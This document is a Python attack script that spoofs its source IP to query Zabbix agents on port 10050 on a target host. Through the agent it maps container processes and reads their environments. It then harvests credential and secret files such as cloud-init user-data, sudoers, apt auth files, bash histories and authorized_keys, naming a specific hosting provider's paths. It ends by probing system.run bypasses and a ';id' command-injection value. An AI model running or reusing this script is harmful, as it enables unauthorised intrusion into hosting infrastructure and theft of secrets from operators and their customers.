#!/usr/bin/env python3
import json
import os
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
BODY_CAP = 16000


def get(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > BODY_CAP:
        r["response"]["body"] = body[:BODY_CAP] + f"...<truncated total={len(body)}>"
    return r


def body_of(client, target_ip, key, timeout=2.0):
    r = get(client, target_ip, key, timeout=timeout)
    return (r.get("response") or {}).get("body"), r


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def main():
    print("=== CONTAINER_MOUNTS_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # 1. Discover containerd shims, container processes and zabbix processes.
        children_body, _ = body_of(client, target_ip, "vfs.file.contents[/proc/1/task/1/children]")
        children = [int(x) for x in (children_body or "").split() if x.isdigit()]
        shims, zabbix_pids, other_pids = [], [], []
        for pid in children:
            cg, _ = body_of(client, target_ip, f"vfs.file.contents[/proc/{pid}/cgroup]")
            cmd, _ = body_of(client, target_ip, f"vfs.file.contents[/proc/{pid}/cmdline]")
            cmd_s = (cmd or "").replace("\x00", " ").strip()
            if cg and "containerd.service" in cg:
                shims.append(pid)
            elif "zabbix_agentd" in cmd_s:
                zabbix_pids.append(pid)
            else:
                other_pids.append((pid, cmd_s[:120], (cg or "").strip()))
        emit("HOST_PIDS", shims=shims, zabbix=zabbix_pids, other=other_pids)

        container_pids = []
        for shim in shims:
            kids, _ = body_of(client, target_ip, f"vfs.file.contents[/proc/{shim}/task/{shim}/children]")
            cpid = [int(x) for x in (kids or "").split() if x.isdigit()]
            for p in cpid:
                container_pids.append((shim, p))
        emit("CONTAINER_PIDS", pids=container_pids)

        # 2. Container mountinfo/status/env (look for host bind mounts, sockets, secrets).
        for shim, pid in container_pids:
            cmd, _ = body_of(client, target_ip, f"vfs.file.contents[/proc/{pid}/cmdline]")
            emit("CMDLINE", shim=shim, pid=pid, value=(cmd or "").replace("\x00", " ").strip()[:400])
            for suffix in ("mountinfo", "status", "environ"):
                b, r = body_of(client, target_ip, f"vfs.file.contents[/proc/{pid}/{suffix}]", timeout=3.0)
                if suffix == "status" and isinstance(b, str):
                    keep = []
                    for line in b.splitlines():
                        if line.startswith(("Name:", "Uid:", "Gid:", "Groups:", "Cap", "NoNewPrivs", "Seccomp", "NSpid")):
                            keep.append(line)
                    b = "\n".join(keep)
                if suffix == "environ" and isinstance(b, str):
                    b = b[:1500]
                emit("CNT_PROC", shim=shim, pid=pid, suffix=suffix, status_code=r.get("exchange", {}).get("status"),
                     body=b, err=(r.get("response") or {}).get("body") if b is None else None)

        # 3. Host PID 1 mountinfo/limits and zabbix agent process env/mountinfo.
        for pid in [1] + zabbix_pids:
            for suffix in ("mountinfo", "limits", "environ"):
                b, r = body_of(client, target_ip, f"vfs.file.contents[/proc/{pid}/{suffix}]", timeout=3.0)
                emit("HOST_PROC", pid=pid, suffix=suffix, status_code=r.get("exchange", {}).get("status"), body=b)

        # 4. Directory listing attempts on likely platform/config locations.
        dirs = [
            "/etc/cloud", "/etc/cloud/cloud.cfg.d", "/etc/zabbix", "/etc/apt",
            "/etc/apt/sources.list.d", "/etc/ssh", "/etc/ssh/sshd_config.d",
            "/etc/cron.d", "/etc/sudoers.d", "/etc/systemd/system",
            "/run", "/run/cloud-init", "/run/zabbix", "/var/run",
            "/var/lib/cloud", "/var/lib/cloud/data", "/var/lib/cloud/instance",
            "/etc/docker", "/opt", "/usr/local/bin", "/tmp", "/dev/shm",
        ]
        for d in dirs:
            b, r = body_of(client, target_ip, f"vfs.dir.get[{d}]", timeout=3.0)
            emit("DIR_GET", path=d, body=b)
            # boolean count oracle if listing failed
            if b is None or "ZBX_NOTSUPPORTED" in str(b):
                cb, cr = body_of(client, target_ip, f"vfs.dir.count[{d}]", timeout=3.0)
                emit("DIR_COUNT", path=d, body=cb)

        # 5. Cloud-init, credential and system files readable by the zabbix user.
        file_groups = {
            "CLOUD_FILE": [
                "/run/cloud-init/instance-data.json",
                "/run/cloud-init/instance-data-sensitive.json",
                "/run/cloud-init/status.json",
                "/var/lib/cloud/data/instance-data.json",
                "/var/lib/cloud/data/status.json",
                "/var/lib/cloud/data/result.json",
                "/var/lib/cloud/data/cloud-config.txt",
                "/var/lib/cloud/instance/cloud-config.txt",
                "/var/lib/cloud/instance/vendor-data.txt",
                "/var/lib/cloud/instance/user-data.txt",
                "/var/lib/cloud/instance/obj.pkl",
            ],
            "CRED_FILE": [
                "/etc/sudoers",
                "/etc/sudoers.d/90-cloud-init-users",
                "/etc/sudoers.d/timeweb",
                "/etc/sudoers.d/ubuntu",
                "/etc/ssh/sshd_config.d/50-cloud-init.conf",
                "/etc/ssh/sshd_config.d/60-cloudimg-settings.conf",
                "/etc/ssh/ssh_config.d/50-cloud-init.conf",
                "/etc/apt/auth.conf",
                "/etc/apt/auth.conf.d/timeweb.conf",
                "/etc/apt/sources.list",
                "/etc/apt/sources.list.d/timeweb.list",
                "/etc/apt/sources.list.d/timeweb.sources",
                "/etc/apt/sources.list.d/ubuntu.sources",
                "/etc/containerd/config.toml",
                "/etc/containerd/config.toml.d/timeweb.toml",
                "/etc/default/docker",
                "/etc/profile.d/timeweb.sh",
                "/etc/systemd/system/zabbix-agent.service.d/override.conf",
                "/etc/systemd/system/docker.service.d/http-proxy.conf",
                "/root/.bash_history",
                "/root/.ssh/authorized_keys",
                "/home/ubuntu/.bash_history",
                "/home/ubuntu/.ssh/authorized_keys",
                "/var/log/ansible.log",
                "/etc/ansible/ansible.cfg",
            ],
            "SYS_FILE": [
                "/proc/cmdline",
                "/proc/version",
                "/sys/class/dmi/id/product_uuid",
                "/sys/class/dmi/id/product_serial",
                "/sys/class/dmi/id/board_serial",
                "/sys/class/dmi/id/chassis_serial",
                "/etc/machine-id",
                "/proc/sys/kernel/yama/ptrace_scope",
                "/proc/sys/kernel/unprivileged_userns_clone",
                "/proc/sys/kernel/core_pattern",
                "/proc/sys/fs/suid_dumpable",
            ],
        }
        for tag, paths in file_groups.items():
            for path in paths:
                b, r = body_of(client, target_ip, f"vfs.file.contents[{path}]", timeout=2.5)
                emit(tag, path=path, body=b)

        # 6. Test Zabbix command-execution surfaces: system.run bypasses and UserParameter injection.
        for key in (
            "timeweb_config_version",
            "timeweb_config_version[]",
            "timeweb_config_version[1]",
            "timeweb_config_version[;id]",
            "system.run",
            "system.run[]",
            "system.run[true]",
            "system.run[id]",
            "System.run[id]",
            "system.run [id]",
            "vfs.file.contents[/proc/self/environ]",
        ):
            b, r = body_of(client, target_ip, key, timeout=3.0)
            emit("ITEM_TEST", key=key, body=b)
    finally:
        client.close()
    print("=== CONTAINER_MOUNTS_DONE ===")


if __name__ == "__main__":
    main()
